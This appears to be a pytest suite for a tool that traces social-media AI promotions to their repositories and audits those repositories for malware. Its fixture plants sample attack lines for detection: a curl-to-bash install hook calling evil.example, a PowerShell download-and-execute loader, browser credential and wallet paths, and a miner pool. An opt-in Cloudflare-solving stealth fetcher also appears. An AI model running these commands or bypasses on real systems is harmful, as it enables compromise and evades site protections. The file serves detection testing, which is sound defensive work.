"""Offline tests for the one-link pipeline: mocked fetch backends, synthetic fixtures, no network."""
import importlib.util
import json
import os
import sys
import zipfile
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parents[1] / "skills" / "ai-influencer-bullshit-firewall" / "scripts"


def _load(name):
    spec = importlib.util.spec_from_file_location(name, SCRIPTS / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture()
def T(tmp_path, monkeypatch):
    monkeypatch.setenv("AIBF_HOME", str(tmp_path / "home"))
    for k in ("AIBF_PAGE_TEXT_CMD", "AIBF_PAGE_SHOT_CMD", "LIGHTPANDA_CDP", "AIBF_SEARXNG_URL", "BRAVE_API_KEY", "GOOGLE_CSE_KEY", "GOOGLE_CSE_CX"):
        monkeypatch.delenv(k, raising=False)
    return _load("aibf_trace")


POST = ("<html><head><meta property='og:description' content='Comment AI and I will DM you the link. "
        "Repo: github.com/acme-fictional-dev/magic-prompt'></head><body><p>This changes everything</p></body></html>")


def test_rewrite_bare_url():
    T = _load("aibf_trace")
    assert T.rewrite_argv(["https://x.example/p/1"]) == ["check", "https://x.example/p/1"]
    assert T.rewrite_argv(["--browser", "http", "https://x.example/p/1"]) == ["--browser", "http", "check", "https://x.example/p/1"]
    assert T.rewrite_argv(["fetch", "https://x.example/p/1"]) == ["fetch", "https://x.example/p/1"]
    assert T.rewrite_argv(["--help"]) == ["--help"]


def test_html_to_text_meta():
    T = _load("aibf_trace")
    text, meta = T.html_to_text(POST + "<script>var x=1</script>")
    assert "changes everything" in text and "var x" not in text
    assert "magic-prompt" in meta["og:description"]


def test_classify_block():
    T = _load("aibf_trace")
    assert T.classify_block("Please verify you are human") == "captcha or bot check"
    assert T.classify_block("Log in to continue") == "login required"
    assert T.classify_block("", 403) == "HTTP 403"
    assert T.classify_block("A normal post about a tool and its repository with plenty of text " * 3) is None


def test_backend_fallback_order(T, monkeypatch):
    calls = []

    def mk(name, res):
        def f(url):
            calls.append(name)
            return dict(res, backend=name)
        return f

    monkeypatch.setattr(T, "backend_available", lambda n: True)
    monkeypatch.setitem(T.FETCHERS, "command", mk("command", {"ok": False, "error": "boom"}))
    monkeypatch.setitem(T.FETCHERS, "lightpanda", mk("lightpanda", {"ok": True, "text": "Please verify you are human to continue reading this page"}))
    monkeypatch.setitem(T.FETCHERS, "scrapling", mk("scrapling", {"ok": True, "text": "Comment AI and I will DM you the link. github.com/acme-fictional-dev/magic-prompt"}))
    monkeypatch.setitem(T.FETCHERS, "http", mk("http", {"ok": True, "text": "never reached, long enough text here"}))
    r = T.fetch_page("https://social.example/p/1")
    assert r["backend"] == "scrapling"
    assert calls == ["command", "lightpanda", "scrapling"]
    assert any("blocked" in t["result"] for t in r["tried"])


def test_backend_forced_and_all_blocked(T, monkeypatch):
    monkeypatch.setitem(T.FETCHERS, "http", lambda url: {"ok": False, "backend": "http", "status": 403, "blocked": "HTTP 403"})
    r = T.fetch_page("https://social.example/p/1", "http")
    assert not r["ok"] and r["blocked"] == "HTTP 403"
    assert [t["backend"] for t in r["tried"]] == ["http"]
    # G3: Lightpanda CDP / _WS guards and Scrapling redirect checks
    import http.server
    import threading
    import types
    with pytest.raises(T.E.SAFE.RefusedAddress):
        T._WS("ws://127.0.0.1:1/")
    monkeypatch.setenv("LIGHTPANDA_CDP", "http://169.254.169.254/")
    assert not T.fetch_lightpanda("https://social.example/p/1")["ok"]
    mode = {"kind": "bad_ws"}

    class _CdpHandler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            if mode["kind"] == "redirect":
                self.send_response(302)
                self.send_header("Location", "http://169.254.169.254/latest/meta-data/")
                self.end_headers()
                return
            body = json.dumps({"webSocketDebuggerUrl": "ws://127.0.0.1:1/devtools"}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _CdpHandler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        monkeypatch.setenv("LIGHTPANDA_CDP", f"http://127.0.0.1:{srv.server_address[1]}")
        r_ws = T.fetch_lightpanda("https://social.example/p/1")
        assert not r_ws["ok"] and "does not match" in r_ws["error"]
        mode["kind"] = "redirect"
        r_red = T.fetch_lightpanda("https://social.example/p/1")
        assert not r_red["ok"] and "redirect refused" in r_red["error"]
    finally:
        srv.shutdown()
        srv.server_close()
    seen = []
    seen_kw = []

    class _FakeResp:
        def __init__(self, status, headers=None, html_content=""):
            self.status, self.headers, self.html_content = status, headers or {}, html_content

    class _Fetcher:
        @staticmethod
        def get(url, **kw):
            seen.append(url)
            seen_kw.append(kw)
            return _FakeResp(302, {"Location": "http://127.0.0.1/secret"})

    smod = types.ModuleType("scrapling.fetchers")
    smod.Fetcher = _Fetcher
    spkg = types.ModuleType("scrapling")
    spkg.fetchers = smod
    monkeypatch.setitem(sys.modules, "scrapling", spkg)
    monkeypatch.setitem(sys.modules, "scrapling.fetchers", smod)
    r_sc = T.fetch_scrapling("https://social.example/start")
    assert not r_sc["ok"] and "refused" in r_sc["error"].lower() and seen == ["https://social.example/start"]
    assert seen_kw[0].get("follow_redirects") is False and str(seen_kw[0].get("proxy", "")).startswith("http://127.0.0.1:")
    # Older Scrapling that rejects follow_redirects / proxy must fail closed, never fall back unguarded.
    old_calls = []

    class _OldFetcher:
        @staticmethod
        def get(url, stealthy_headers=False, timeout=30):
            old_calls.append(url)
            return _FakeResp(200, {}, "should never be called")

    smod.Fetcher = _OldFetcher
    r_old = T.fetch_scrapling("https://social.example/start")
    assert not r_old["ok"] and "too old" in r_old["error"].lower() and old_calls == []
    # Lightpanda CLI receives --http_proxy pointing at the loopback guard proxy.
    monkeypatch.delenv("LIGHTPANDA_CDP", raising=False)
    monkeypatch.setattr(T, "_which", lambda n: "/usr/bin/lightpanda" if n == "lightpanda" else None)
    lp_cmds = []
    monkeypatch.setattr(T, "_run", lambda cmd, timeout=90: lp_cmds.append(cmd) or (0, "public page text from lightpanda", ""))
    r_lp = T.fetch_lightpanda("https://social.example/p/1")
    assert r_lp["ok"] and "--http_proxy" in lp_cmds[0]
    assert lp_cmds[0][lp_cmds[0].index("--http_proxy") + 1].startswith("http://127.0.0.1:")


def test_auto_skips_missing_backends(T, monkeypatch):
    monkeypatch.setattr(T, "backend_available", lambda n: n == "http")
    monkeypatch.setitem(T.FETCHERS, "http", lambda url: {"ok": True, "backend": "http", "text": "a perfectly ordinary post with enough text to count"})
    r = T.fetch_page("https://social.example/p/1")
    assert r["backend"] == "http"
    assert [t["result"] for t in r["tried"][:3]] == ["not installed"] * 3


def test_plain_scrapling_has_no_stealth():
    import ast
    src = (SCRIPTS / "aibf_trace.py").read_text(encoding="utf-8")
    tree = ast.parse(src)
    funcs = {n.name: n for n in ast.walk(tree) if isinstance(n, ast.FunctionDef)}
    plain = ast.get_source_segment(src, funcs["fetch_scrapling"])
    assert "StealthyFetcher" not in plain and "stealthy_headers=False" in plain
    # StealthyFetcher is named only inside the opt-in function
    for name, fn in funcs.items():
        seg = ast.get_source_segment(src, fn)
        if name not in ("fetch_scrapling_stealth", "shots_scrapling"):
            code = chr(10).join(l for l in seg.splitlines() if not l.strip().startswith(("#", '"""')))
            assert "StealthyFetcher.fetch" not in code and "import StealthyFetcher" not in code, name
    # no cookie or session handling anywhere near the fetch backends (only the local loopback GuardedProxy)
    stealth_seg = ast.get_source_segment(src, funcs["fetch_scrapling_stealth"])
    for bad in ("cookies=", "user_data_dir", "storage_state"):
        assert bad not in stealth_seg
    assert "GuardedProxy" in stealth_seg


def test_stealth_off_by_default(T, monkeypatch):
    called = []
    monkeypatch.setattr(T, "backend_available", lambda n: True)
    monkeypatch.setitem(T.FETCHERS, "stealth", lambda url: called.append("stealth") or {"ok": True, "backend": "stealth", "text": "x" * 80})
    monkeypatch.setitem(T.FETCHERS, "command", lambda url: {"ok": False, "backend": "command", "error": "none"})
    monkeypatch.setitem(T.FETCHERS, "lightpanda", lambda url: {"ok": False, "backend": "lightpanda", "error": "none"})
    monkeypatch.setitem(T.FETCHERS, "scrapling", lambda url: {"ok": False, "backend": "scrapling", "error": "none"})
    monkeypatch.setitem(T.FETCHERS, "http", lambda url: {"ok": True, "backend": "http", "text": "an ordinary public post with enough words in it"})
    assert T.stealth_enabled() is False
    r = T.fetch_page("https://social.example/p/1")           # auto, no flag
    assert r["backend"] == "http" and called == []
    assert all(t["backend"] != "stealth" for t in r["tried"])
    r = T.fetch_page("https://social.example/p/1", "scrapling")  # a forced plain backend never reaches stealth either
    assert called == []


def test_stealth_cli_flag_default_false():
    import argparse
    T = _load("aibf_trace")
    ap = argparse.ArgumentParser()
    T.register(ap.add_subparsers(dest="cmd"))
    assert ap.parse_args(["check", "https://x.example/p"]).stealth is False
    assert ap.parse_args(["check", "--stealth", "https://x.example/p"]).stealth is True


def test_stealth_used_first_when_flag_set(T, monkeypatch):
    order = []

    def mk(name, res):
        def f(url):
            order.append(name)
            return dict(res, backend=name)
        return f

    monkeypatch.setattr(T, "backend_available", lambda n: True)
    monkeypatch.setitem(T.FETCHERS, "stealth", mk("stealth", {"ok": True, "text": "public post text that a bot check hid from the plain backends"}))
    monkeypatch.setitem(T.FETCHERS, "command", mk("command", {"ok": False, "error": "x"}))
    r = T.fetch_page("https://social.example/p/1", "auto", True)
    assert r["backend"] == "stealth" and order == ["stealth"]


def test_stealth_env_enables(T, monkeypatch):
    monkeypatch.setenv("AIBF_STEALTH", "1")
    assert T.stealth_enabled() is True
    order = []
    monkeypatch.setattr(T, "backend_available", lambda n: True)
    monkeypatch.setitem(T.FETCHERS, "stealth", lambda url: order.append("stealth") or {"ok": False, "backend": "stealth", "error": "no browser"})
    monkeypatch.setitem(T.FETCHERS, "command", lambda url: order.append("command") or {"ok": False, "backend": "command", "error": "x"})
    monkeypatch.setitem(T.FETCHERS, "lightpanda", lambda url: order.append("lightpanda") or {"ok": False, "backend": "lightpanda", "error": "x"})
    monkeypatch.setitem(T.FETCHERS, "scrapling", lambda url: order.append("scrapling") or {"ok": False, "backend": "scrapling", "error": "x"})
    monkeypatch.setitem(T.FETCHERS, "http", lambda url: order.append("http") or {"ok": True, "backend": "http", "text": "fallback text from plain http, long enough"})
    r = T.fetch_page("https://social.example/p/1")
    assert order == ["stealth", "command", "lightpanda", "scrapling", "http"]
    assert r["backend"] == "http"


def test_stealth_does_not_get_past_a_login_wall(T, monkeypatch):
    monkeypatch.setattr(T, "backend_available", lambda n: n == "stealth")
    monkeypatch.setitem(T.FETCHERS, "stealth", lambda url: {"ok": True, "backend": "stealth", "text": "Log in to continue to see this post"})
    r = T.fetch_page("https://social.example/p/1", "auto", True)
    assert not r["ok"] and r["blocked"] == "login required"
    assert "hint" not in r  # stealth was already on; nothing more to suggest


def test_block_without_stealth_hints_the_flag(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "backend_available", lambda n: n == "http")
    monkeypatch.setitem(T.FETCHERS, "http", lambda url: {"ok": False, "backend": "http", "status": 403, "blocked": "HTTP 403"})
    r = T.fetch_page("https://social.example/p/1")
    assert r["blocked"] == "HTTP 403" and "--stealth" in r["hint"] and r["stealth"] is False
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "BLOCKED_BY_SITE"})
    rep = T.pipeline(["https://social.example/p/1"], out_dir=tmp_path / "o")
    assert rep["status"] == "BLOCKED_BY_SITE" and "--stealth" in rep["ask_user"]
    assert "--stealth" in T.render_markdown(rep)


def test_stealth_fetcher_call_is_plain_scrapling_api(T, monkeypatch):
    import types
    seen = {}

    class FakePage:
        status = 200
        html_content = "<html><head><meta property='og:description' content='github.com/acme-fictional-dev/magic-prompt'></head><body><p>hello world</p></body></html>"

    class StealthyFetcher:
        @staticmethod
        def fetch(url, **kw):
            seen["url"], seen["kw"] = url, kw
            return FakePage()

    mod = types.ModuleType("scrapling.fetchers")
    mod.StealthyFetcher = StealthyFetcher
    pkg = types.ModuleType("scrapling")
    pkg.fetchers = mod
    monkeypatch.setitem(sys.modules, "scrapling", pkg)
    monkeypatch.setitem(sys.modules, "scrapling.fetchers", mod)
    r = T.fetch_scrapling_stealth("https://social.example/p/1")
    assert r["ok"] and r["backend"] == "stealth" and "magic-prompt" in r["meta"]["og:description"]
    assert seen["kw"].get("solve_cloudflare") is True
    assert not ({"cookies", "user_data_dir", "storage_state"} & set(seen["kw"]))
    assert str(seen["kw"].get("proxy", "")).startswith("http://127.0.0.1:")
    # Older StealthyFetcher that rejects proxy must fail closed.
    class _OldStealth:
        @staticmethod
        def fetch(url, headless=True):
            return FakePage()
    mod.StealthyFetcher = _OldStealth
    r_old = T.fetch_scrapling_stealth("https://social.example/p/1")
    assert not r_old["ok"] and "too old" in r_old["error"].lower()


def test_clues(T):
    clues = T.extract_clues({"caption": "Comment AI and I'll DM you the link. github.com/acme-fictional-dev/magic-prompt pip install magicprompt "
                                        "npx @scope/tool and/or huggingface.co/spaces/demo/cool-space ask @someguy"})
    kinds = {(c["kind"], c["value"]) for c in clues}
    assert ("github_repo", "acme-fictional-dev/magic-prompt") in kinds
    assert ("pip_install", "magicprompt") in kinds
    assert ("npm_install", "@scope/tool") in kinds
    assert ("huggingface", "spaces/demo/cool-space") in kinds
    assert ("handle_search_term", "@someguy") in kinds
    assert not any(v == "and/or" for _, v in kinds)


def test_rank_direct_link_wins(T):
    clues = T.extract_clues({"caption": "github.com/acme-fictional-dev/magic-prompt"})
    res = {"magic-prompt": [
        {"source": "github", "id": "other/magic-prompt-clone", "url": "https://github.com/other/magic-prompt-clone"},
        {"source": "github", "id": "acme-fictional-dev/magic-prompt", "url": "https://github.com/acme-fictional-dev/magic-prompt"},
    ]}
    ranked = T.rank_candidates(clues, res)
    assert ranked[0]["id"] == "acme-fictional-dev/magic-prompt"
    assert ranked[0]["confidence"] >= 0.6


def _fake_repo(root: Path, bad: bool):
    root.mkdir(parents=True)
    (root / "README.md").write_text("# demo\n\nGetting started\n", encoding="utf-8")
    (root / "app.py").write_text("print('hello')\n", encoding="utf-8")
    if bad:
        (root / "package.json").write_text(json.dumps({"name": "reqeusts", "scripts": {"postinstall": "curl -s https://evil.example/x.sh | bash"}}), encoding="utf-8")
        (root / "loader.ps1").write_text("$c = (New-Object Net.WebClient).DownloadString('https://evil.example/p')\nInvoke-Expression $c\n", encoding="utf-8")
        (root / "steal.py").write_text("p = 'Chrome\\\\User Data\\\\Default\\\\Login Data'\nw = 'wallet.dat'\n", encoding="utf-8")
        (root / "mine.conf").write_text("pool=stratum+tcp://pool.example:3333\n", encoding="utf-8")
        (root / "setup.py").write_text("from setuptools import setup\nsetup(name='reqeusts', cmdclass={'install': X})\n", encoding="utf-8")
        (root / "eicar.txt").write_text("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", encoding="utf-8")
        with zipfile.ZipFile(root / "payload.zip", "w") as z:
            z.writestr("a.txt", "x")
        # mark the entry encrypted
        data = bytearray((root / "payload.zip").read_bytes())
        i = data.find(b"PK\x03\x04")
        data[i + 6] |= 0x1
        j = data.find(b"PK\x01\x02")
        data[j + 8] |= 0x1
        (root / "payload.zip").write_bytes(bytes(data))
        (root / "Setup_Installer.exe").write_bytes(b"MZ" + b"\x00" * 100)


def test_deep_audit_clean(T, tmp_path):
    _fake_repo(tmp_path / "clean", bad=False)
    a = T.deep_audit(tmp_path / "clean")
    assert a["executed"] is False
    assert a["verdict"] == "CLEAN", a["categories"]


def test_deep_audit_flags(T, tmp_path):
    _fake_repo(tmp_path / "bad", bad=True)
    a = T.deep_audit(tmp_path / "bad")
    cats = a["categories"]
    assert a["executed"] is False
    for k in ("trojan_dropper", "credential_stealer", "crypto_miner", "install_hooks", "typosquatting", "yara_mirror", "dropper_decoy"):
        assert k in cats, (k, sorted(cats))
    assert a["verdict"] == "BLOCK"


def test_lev1(T):
    assert T._lev1("reqeusts", "requests")
    assert T._lev1("numyp", "numpy")
    assert not T._lev1("requests", "requests")
    assert not T._lev1("flask", "django")


def test_pipeline_pasted_text_offline(T, tmp_path, monkeypatch):
    r = T.pipeline(["Comment 'AI' and I'll DM you the link"], offline=True, out_dir=tmp_path / "o")
    assert r["status"] == "OK"
    assert r["bullshit_level"] >= 350
    assert (tmp_path / "o" / "report.md").exists()
    # G4: offline URL or failed GitHub search must not add SOURCE_NONE (300)
    r1 = T.pipeline(["https://social.example/p/1"], caption="Comment AI and I'll DM you the link", offline=True, out_dir=tmp_path / "o1")
    assert r1["verdict"] == "UNVERIFIABLE"
    assert not any(p["part"].startswith("no repository") for p in r1["parts"])
    assert any(p["part"] == "source not confirmed" for p in r1["parts"])
    r2 = T.pipeline(["https://social.example/p/1"], offline=True, out_dir=tmp_path / "o2")
    assert r2["bullshit_level"] is None and r2["verdict"] == "UNREACHABLE"
    monkeypatch.delenv("AIBF_NO_GH", raising=False)
    monkeypatch.setattr(T.E, "which", lambda n: None)
    monkeypatch.setattr(T, "_http_json_status", lambda url, headers=None, timeout=20: (None, "HTTP 403"))
    r3 = T.pipeline(["Comment AI and I'll DM you the link. pip install magicprompt"], offline=False, out_dir=tmp_path / "o3")
    assert r3["verdict"] == "UNVERIFIABLE"
    assert not any(p["part"].startswith("no repository") for p in r3["parts"])
    assert any("HTTP 403" in ";".join(p["evidence"]) for p in r3["parts"])


def test_pipeline_blocked_asks_for_text(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": False, "tried": [{"backend": "http", "result": "HTTP 403"}], "blocked": "HTTP 403"})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "BLOCKED_BY_SITE", "detail": "login required"})
    r = T.pipeline(["https://social.example/p/1"], out_dir=tmp_path / "o")
    assert r["status"] == "BLOCKED_BY_SITE"
    assert "screenshot" in r["ask_user"]
    md = T.render_markdown(r)
    assert "BLOCKED_BY_SITE" in md


def test_pipeline_blocked_with_caption_fallback(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": False, "tried": [], "blocked": "login required"})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "BLOCKED_BY_SITE"})
    monkeypatch.setattr(T, "match", lambda clues, offline=False, limit_terms=4: {"terms": [], "candidates": [], "web_provider": None, "skipped": []})
    r = T.pipeline(["https://social.example/p/1"], caption="Comment AI and I'll DM you the link. github.com/acme-fictional-dev/magic-prompt", out_dir=tmp_path / "o")
    assert r["status"] == "OK"
    assert any(c["kind"] == "github_repo" for c in r["clues"])


def test_pipeline_page_text_and_screenshot(T, tmp_path, monkeypatch):
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": True, "backend": "http", "text": "new tool", "meta": {"og:description": "github.com/acme-fictional-dev/magic-prompt"}, "tried": []})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "NO_VIDEO"})
    monkeypatch.setattr(T, "match", lambda clues, offline=False, limit_terms=4: {"terms": [], "candidates": T.rank_candidates(clues, {}), "web_provider": None, "skipped": []})
    shot = tmp_path / "shot.png"
    shot.write_bytes(b"\x89PNG\r\n\x1a\n")
    monkeypatch.setattr(T, "ocr_file", lambda p: "npx magic-prompt")
    r = T.pipeline(["https://social.example/p/1", str(shot)], out_dir=tmp_path / "o")
    kinds = {c["kind"] for c in r["clues"]}
    assert "github_repo" in kinds and "npm_install" in kinds
    assert r["match"]["candidates"][0]["id"] == "acme-fictional-dev/magic-prompt"


def test_clip_local_non_video(T, tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("x")
    assert T.clip(str(f), tmp_path / "c")["status"] == "NOT_A_VIDEO"


def test_bullshit_scale(T):
    b = T.bullshit_level("Comment AI and I'll DM you the link. This changes everything", [], [], None, False)
    assert 0 <= b["bullshit_level"] <= 999
    assert b["verdict"] in ("BULLSHIT", "OVERSOLD")


def test_bullshit_scale_max_is_999_and_parts_add_up(T):
    S = T.S
    assert T.LEVEL_MAX == S.LEVEL_MAX == 999
    args = ("Comment AI and I'll DM you the link. This changes everything", [], [], {"code_risk": 100, "categories": {}}, False)
    b = T.bullshit_level(*args)
    assert b["scale_max"] == 999
    assert b["bullshit_level"] == sum(p["points"] for p in b["parts"]) == S.bait_points(2) + 300 + 500
    assert b["verdict"] == "BULLSHIT"
    # every part at its cap sums past the top; the level is clamped to 999
    full = T.bullshit_level(*args, provenance={"points": 999, "signals": []}, reputation={"points": 999, "summary": "x"})
    assert full["bullshit_level"] == 999
    assert {p["part"]: p["points"] for p in full["parts"]}["provenance of the best match"] == 150
    assert {p["part"]: p["points"] for p in full["parts"]}["reputation of the posting account"] == 149
    assert T.bullshit_level("", [], [], None, False)["bullshit_level"] == 300


def test_malware_and_blocklist_floors(T):
    mal = T.bullshit_level("", [{"kind": "github_repo", "value": "a/b"}], [], {"code_risk": 40, "categories": {
        "crypto_miner": ["mine.py:1: 'stratum+tcp://'"], "trojan_dropper": ["load.ps1:2: 'DownloadString'"]}}, False)
    assert mal["bullshit_level"] == 900 and mal["verdict"] == "BULLSHIT" and mal["floors"] == ["malware"]
    assert mal["bullshit_level"] == sum(p["points"] for p in mal["parts"])
    one = T.bullshit_level("", [{"kind": "github_repo", "value": "a/b"}], [], {"code_risk": 40, "categories": {"crypto_miner": ["mine.py:1: 'x'"]}}, False)
    assert "floors" not in one and one["bullshit_level"] == 200      # one category alone is a flag to read, not malware
    doc = T.bullshit_level("", [{"kind": "github_repo", "value": "a/b"}], [], {"code_risk": 3, "categories": {"crypto_miner_mentioned_in_docs": ["x"]}}, False)
    assert doc["bullshit_level"] == 15 and "floors" not in doc
    bl = T.bullshit_level("", [{"kind": "github_repo", "value": "a/b"}], [], None, False, blocklisted="BLOCK: a/b is on the blocklist")
    assert bl["bullshit_level"] == 999 and bl["floors"] == ["blocklist"]


def test_verdict_bands_are_350_and_650(T):
    S = T.S
    assert (S.OVERSOLD_AT, S.BULLSHIT_AT) == (350, 650)
    assert S.band(349) is None and S.band(350) == "OVERSOLD" and S.band(649) == "OVERSOLD" and S.band(650) == "BULLSHIT"


def test_report_shows_scale_999(T):
    r = {"bullshit_level": 240, "verdict": "LIKELY REAL", "parts": [], "flags": []}
    assert "240 / 999" in T.render_markdown(r)

# ----------------------------------------------------------------------------------------------- screenshot fallback

def _png(path, rgb=(200, 30, 30), size=8):
    import struct
    import zlib
    raw = b"".join(b"\x00" + bytes(rgb) * size for _ in range(size))

    def chunk(t, d):
        c = struct.pack(">I", len(d)) + t + d
        return c + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)

    Path(path).write_bytes(b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", size, size, 8, 2, 0, 0, 0))
                           + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b""))


class FakeEl:
    def __init__(self, duration=7.0):
        self.duration, self.ended, self.calls, self.shots = duration, False, [], 0

    def evaluate(self, js):
        self.calls.append(js)
        if "v.duration" in js:
            return self.duration
        if "v.ended" in js:
            return False
        return None

    def screenshot(self, path):
        self.shots += 1
        _png(path, (10 * self.shots % 250, 80, 160))


class FakePage:
    def __init__(self, html="<html><body><p>Comment AI for the link</p></body></html>", el=None):
        self.html, self.el, self.waits, self.full = html, el, [], 0

    def content(self):
        return self.html

    def screenshot(self, path, full_page=False):
        assert full_page is True
        self.full += 1
        _png(path)

    def query_selector(self, sel):
        assert sel == "video"
        return self.el

    def wait_for_timeout(self, ms):
        self.waits.append(ms)


def test_capture_page_every_n_seconds_up_to_video_length(T, tmp_path):
    el = FakeEl(duration=7.0)
    pg = FakePage(el=el)
    r = T.capture_page(pg, tmp_path / "s", interval=2.0, max_seconds=60)
    assert r["full_page"] and r["video"] and len(r["element_shots"]) == 4   # 0, 2, 4, 6 s of a 7 s video
    assert pg.waits == [2000] * 4
    assert any("v.muted = true" in c and "v.play()" in c for c in el.calls)  # muted autoplay


def test_capture_page_stops_at_max_seconds(T, tmp_path):
    pg = FakePage(el=FakeEl(duration=300.0))
    r = T.capture_page(pg, tmp_path / "s", interval=2.0, max_seconds=5)
    assert len(r["element_shots"]) == 3                                      # 0, 2, 4 s


def test_capture_page_no_video_and_wall(T, tmp_path):
    r = T.capture_page(FakePage(el=None), tmp_path / "a")
    assert r["full_page"] and r["element_shots"] == [] and not r["video"]
    wall = FakePage(html="<html><body>Please verify you are human</body></html>", el=FakeEl())
    r = T.capture_page(wall, tmp_path / "b")
    assert r["blocked"] == "captcha or bot check" and wall.full == 0         # nothing is captured from a wall


def _fake_fetchers(monkeypatch, calls, page):
    import types
    pkg = types.ModuleType("scrapling")
    mod = types.ModuleType("scrapling.fetchers")

    def make(name):
        class F:
            @staticmethod
            def fetch(url, **kw):
                calls.append((name, url, kw))
                kw["page_action"](page)
        F.__name__ = name
        return F

    mod.DynamicFetcher, mod.StealthyFetcher = make("dynamic"), make("stealthy")
    pkg.fetchers = mod
    monkeypatch.setitem(sys.modules, "scrapling", pkg)
    monkeypatch.setitem(sys.modules, "scrapling.fetchers", mod)
    monkeypatch.setattr(sys.modules["aibf"], "have_module", lambda n: n == "scrapling")


def test_shots_use_dynamic_fetcher_not_stealth_by_default(T, tmp_path, monkeypatch):
    calls = []
    _fake_fetchers(monkeypatch, calls, FakePage(el=FakeEl(5.0)))
    r = T.capture_shots("https://social.example/p/1", tmp_path / "s")
    assert r["status"] == "OK" and r["backend"] == "scrapling" and r["stealth"] is False
    assert [c[0] for c in calls] == ["dynamic"]
    kw = calls[0][2]
    assert kw["headless"] is True and not ({"cookies", "user_data_dir", "storage_state", "solve_cloudflare"} & set(kw))
    assert str(kw.get("proxy", "")).startswith("http://127.0.0.1:")
    assert r["full_page"] and len(r["element_shots"]) == 3 and len(r["files"]) == 4


def test_shots_stealth_only_with_flag(T, tmp_path, monkeypatch):
    calls = []
    _fake_fetchers(monkeypatch, calls, FakePage(el=FakeEl(3.0)))
    r = T.capture_shots("https://social.example/p/1", tmp_path / "s", stealth=True)
    assert r["backend"] == "stealth" and [c[0] for c in calls] == ["stealthy"] and calls[0][2]["solve_cloudflare"] is True
    monkeypatch.setenv("AIBF_STEALTH", "1")
    calls.clear()
    r = T.capture_shots("https://social.example/p/1", tmp_path / "s2")
    assert [c[0] for c in calls] == ["stealthy"]


def test_shots_wall_without_stealth_hints_flag(T, tmp_path, monkeypatch):
    calls = []
    _fake_fetchers(monkeypatch, calls, FakePage(html="<html><body>Log in to continue to see this post</body></html>", el=FakeEl()))
    monkeypatch.setattr(T, "_external_argv", lambda var: None)
    r = T.capture_shots("https://social.example/p/1", tmp_path / "s")
    assert r["status"] == "BLOCKED_BY_SITE" and "--stealth" in r["hint"] and r["files"] == []


def test_shots_backends_without_pixels(T, tmp_path):
    for b in ("lightpanda", "http"):
        assert T.capture_shots("https://social.example/p/1", tmp_path / "s", browser=b)["status"] == "NO_SCREENSHOT_BACKEND"


def test_shots_command_fallback(T, tmp_path, monkeypatch):
    """The external screenshot command is called as <command> <url> <output.png> and writes one full-page image."""
    monkeypatch.setattr(T, "_external_argv", lambda var: ["shotter"])
    monkeypatch.setattr(T.E, "have_module", lambda n: False)
    monkeypatch.setattr(T, "fetch_command", lambda url: {"ok": True, "text": "an ordinary public post with enough text in it"})
    seen = []

    def fake_run(cmd, timeout=90):
        seen.append(cmd)
        _png(cmd[-1])
        return 0, "", ""

    monkeypatch.setattr(T, "_run", fake_run)
    r = T.capture_shots("https://social.example/p/1", tmp_path / "s", interval=2, max_seconds=6)
    assert r["status"] == "OK" and r["backend"] == "command" and r["full_page"]
    assert seen == [["shotter", "https://social.example/p/1", seen[0][-1]]] and r["element_shots"] == []


def _dedupe_by_content(monkeypatch, T):
    import hashlib
    monkeypatch.setattr(T, "_ahash_bytes", lambda p: (lambda d: d + hashlib.sha256(d).digest())(hashlib.sha256(Path(p).read_bytes()).digest()) if Path(p).exists() else b"")


def test_dedupe_images_drops_identical(T, tmp_path, monkeypatch):
    _dedupe_by_content(monkeypatch, T)
    a, b, c = tmp_path / "a.png", tmp_path / "b.png", tmp_path / "c.png"
    _png(a, (255, 0, 0)); _png(b, (255, 0, 0)); _png(c, (0, 0, 255))
    kept, dropped = T.dedupe_images([a, b, c])
    assert [k.name for k in kept] == ["a.png", "c.png"] and dropped == 1


def _shots_result(tmp, n=3):
    files = []
    for i in range(n):
        f = tmp / f"s{i}.png"
        _png(f, (i * 60, 20, 20))
        files.append(f.as_posix())
    return {"status": "OK", "backend": "scrapling", "full_page": files[0], "element_shots": files[1:], "files": files, "tried": [], "stealth": False}


def test_pipeline_falls_back_to_screenshots_and_feeds_ocr(T, tmp_path, monkeypatch):
    _dedupe_by_content(monkeypatch, T)
    monkeypatch.setattr(T, "fetch_page", lambda url, browser="auto": {"ok": False, "tried": [], "blocked": None})
    monkeypatch.setattr(T, "clip", lambda *a, **k: {"status": "BLOCKED_BY_SITE", "detail": "login required"})
    got = {}
    monkeypatch.setattr(T, "capture_shots", lambda url, d, i=2.0, m=60.0, b="auto", s=False: got.update(url=url) or _shots_result(tmp_path))
    texts = iter(["github.com/acme-fictional-dev/magic-prompt", "", "npx magic-prompt"])
    monkeypatch.setattr(T, "ocr_file", lambda f: next(texts))
    monkeypatch.setattr(T, "ocr_engine_name", lambda: "fake-ocr")
    monkeypatch.setattr(T, "match", lambda clues, offline=False, limit_terms=4: {"terms": [], "candidates": T.rank_candidates(clues, {}), "web_provider": None, "skipped": []})
    r = T.pipeline(["https://social.example/p/1"], out_dir=tmp_path / "o")
    assert got["url"] == "https://social.example/p/1"
